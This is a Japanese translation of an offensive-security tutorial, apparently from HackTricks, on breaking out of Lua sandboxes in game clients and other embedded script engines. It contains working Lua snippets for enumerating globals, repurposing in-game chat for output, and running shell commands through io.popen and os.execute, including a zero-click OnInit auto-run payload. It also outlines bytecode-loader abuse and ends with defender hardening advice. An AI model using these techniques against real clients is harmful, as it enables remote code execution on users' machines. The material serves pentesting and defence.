# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Luaサンドボックスを突破する（組み込みVM、ゲームクライアント）

{{#include ../../../banners/hacktricks-training.md}}

このページでは、アプリケーション（特にゲームクライアント、プラグイン、アプリ内スクリプトエンジン）に組み込まれたLua「サンドボックス」を列挙し、突破するための実践的な手法を紹介します。多くのエンジンは制限付きのLua環境を公開していますが、強力なグローバル変数にアクセスできる状態のままになっており、バイトコードローダーが公開されている場合は、任意のコマンド実行やネイティブメモリの破壊さえ可能になります。

主な機能:
- VMを未知の環境として扱い、_Gを列挙して、危険なプリミティブのうち何にアクセスできるかを調べましょう。
- stdout/printがブロックされている場合は、VM内のUI/IPCチャネルを出力先として悪用し、結果を確認しましょう。
- io/osが公開されていれば、多くの場合、コマンドを直接実行できます（io.popen、os.execute）。
- load/loadstring/loadfileが公開されていれば、細工したLuaバイトコードの実行によって、一部のバージョンではメモリ安全性を破れる可能性があります（≤5.1では検証器を回避可能、5.2では検証器が削除されています）。これにより、高度なエクスプロイトが可能になります。

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>サンドボックス環境を列挙する

- グローバル環境をダンプして、アクセス可能なテーブルや関数を洗い出します。

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- print()が使えない場合は、VM内のチャネルを別の用途に使いましょう。以下は、サウンド呼び出し後にのみチャット出力が機能する、MMOのハウジング用スクリプトVMの例です。このコードは安定した出力関数を作成します。<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

対象に合わせてこのパターンを応用しましょう。文字列を受け取るテキストボックス、トースト通知、ロガー、UIコールバックは、どれも偵察時の標準出力として機能します。

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>io/osが公開されている場合の直接コマンド実行

サンドボックスで標準ライブラリのioまたはosが引き続き公開されているなら、すぐにコマンドを実行できる可能性があります。

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- 実行はクライアントプロセス内で行われます。外部デバッガーをブロックする多くのアンチチート／アンチデバッグ層も、VM内でのプロセス生成は阻止できません。
- 次の項目も確認してください。package.loadlib（任意のDLL/.soの読み込み）、ネイティブモジュールを伴うrequire、LuaJITのffi（存在する場合）、debugライブラリ（VM内で権限を引き上げられる可能性があります）。

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>自動実行コールバックによるゼロクリックトリガー

ホストアプリケーションがスクリプトをクライアントに送り、VMが自動実行フック（OnInit/OnLoad/OnEnterなど）を公開している場合は、スクリプトの読み込みと同時にドライブバイ侵害を実現できるよう、ペイロードをそこに配置します。<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

スクリプトがクライアントに送信され、自動的に実行される場合、同等のコールバック（OnLoad、OnEnterなど）にもこの手法を応用できます。

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>偵察時に探すべき危険なプリミティブ

_Gを列挙する際は、特に次の項目を探してください。
- io、os：io.popen、os.execute、ファイルI/O、環境へのアクセス。
- load、loadstring、loadfile、dofile：ソースまたはバイトコードを実行します。信頼できないバイトコードの読み込みにつながります。
- package、package.loadlib、require：動的ライブラリの読み込みとモジュールの攻撃対象領域。
- デバッグ：setfenv/getfenv（≤5.1）、getupvalue/setupvalue、getinfo、フック。
- LuaJIT限定：ffi.cdef、ffi.loadを使ってネイティブコードを直接呼び出す。

最小限の使用例（アクセス可能な場合）：

LuaのローダーAPIはバージョンによって変更されています。Lua 5.1では、`load`はリーダー関数から読み込み、`loadstring`は文字列から読み込みます。Lua 5.2の`load`は文字列とリーダー関数のどちらも受け付け、`loadstring`はその同等機能として非推奨になりました。<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>任意のエスカレーション：Luaバイトコードローダーの悪用

load/loadstring/loadfileにアクセスできる一方でio/osが制限されている場合、細工されたLuaバイトコードを実行すると、メモリの漏えいや破壊を可能にするプリミティブにつながることがあります。主な事実：
- Lua ≤ 5.1には、既知のバイパス手法があるバイトコード検証器が搭載されていました。<sup>[[4]](#references)</sup>
- Lua 5.2では検証器が完全に削除されました（公式見解：アプリケーションはプリコンパイル済みチャンクを拒否すべき）。そのため、バイトコードの読み込みが禁止されていない場合、攻撃対象領域が広がります。<sup>[[2]](#references)[[3]](#references)</sup>
- 典型的な手順：VM内の出力を通じてポインターを漏えいさせ、型の混同を引き起こすバイトコード（例：FORLOOPやその他のオペコード周辺）を作成し、その後、任意の読み書きやネイティブコード実行へと移行します。<sup>[[2]](#references)[[4]](#references)</sup>

この手法はエンジンやバージョンに固有であり、リバースエンジニアリングが必要です。詳しい分析、エクスプロイトのプリミティブ、ゲームでのガジェットの例については参考資料を参照してください。

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>検知と強化に関する注意事項（防御側向け）

- サーバー側：ユーザースクリプトを拒否または書き換える。安全なAPIのみを許可リストに登録する。io、os、load/loadstring/loadfile/dofile、package.loadlib、debug、ffiを削除するか、空の環境に束縛する。
- クライアント側：Luaを最小限の_ENVで実行し、バイトコードの読み込みを禁止する。厳格なバイトコード検証器または署名チェックを再導入し、クライアントプロセスからのプロセス生成をブロックする。
- テレメトリー：スクリプト読み込み直後のgameclient → 子プロセス生成を検知し、UI／チャット／スクリプトのイベントと関連付ける。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [AIONクライアント（Lua VM搭載）における10年前のRCE「This House is Haunted」](https://appsec.space/posts/aion-housing-exploit/)
- [2] [バイトコードの分析：FactorioにおけるLuaセキュリティ上の欠陥を解き明かす](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l（2009年）：バイトコード検証器の廃止に関する議論](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Lua 5.1バイトコードの悪用（検証器のバイパス手法と注記をまとめたgist）](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Lua 5.1リファレンスマニュアル](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Lua 5.2リファレンスマニュアル](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
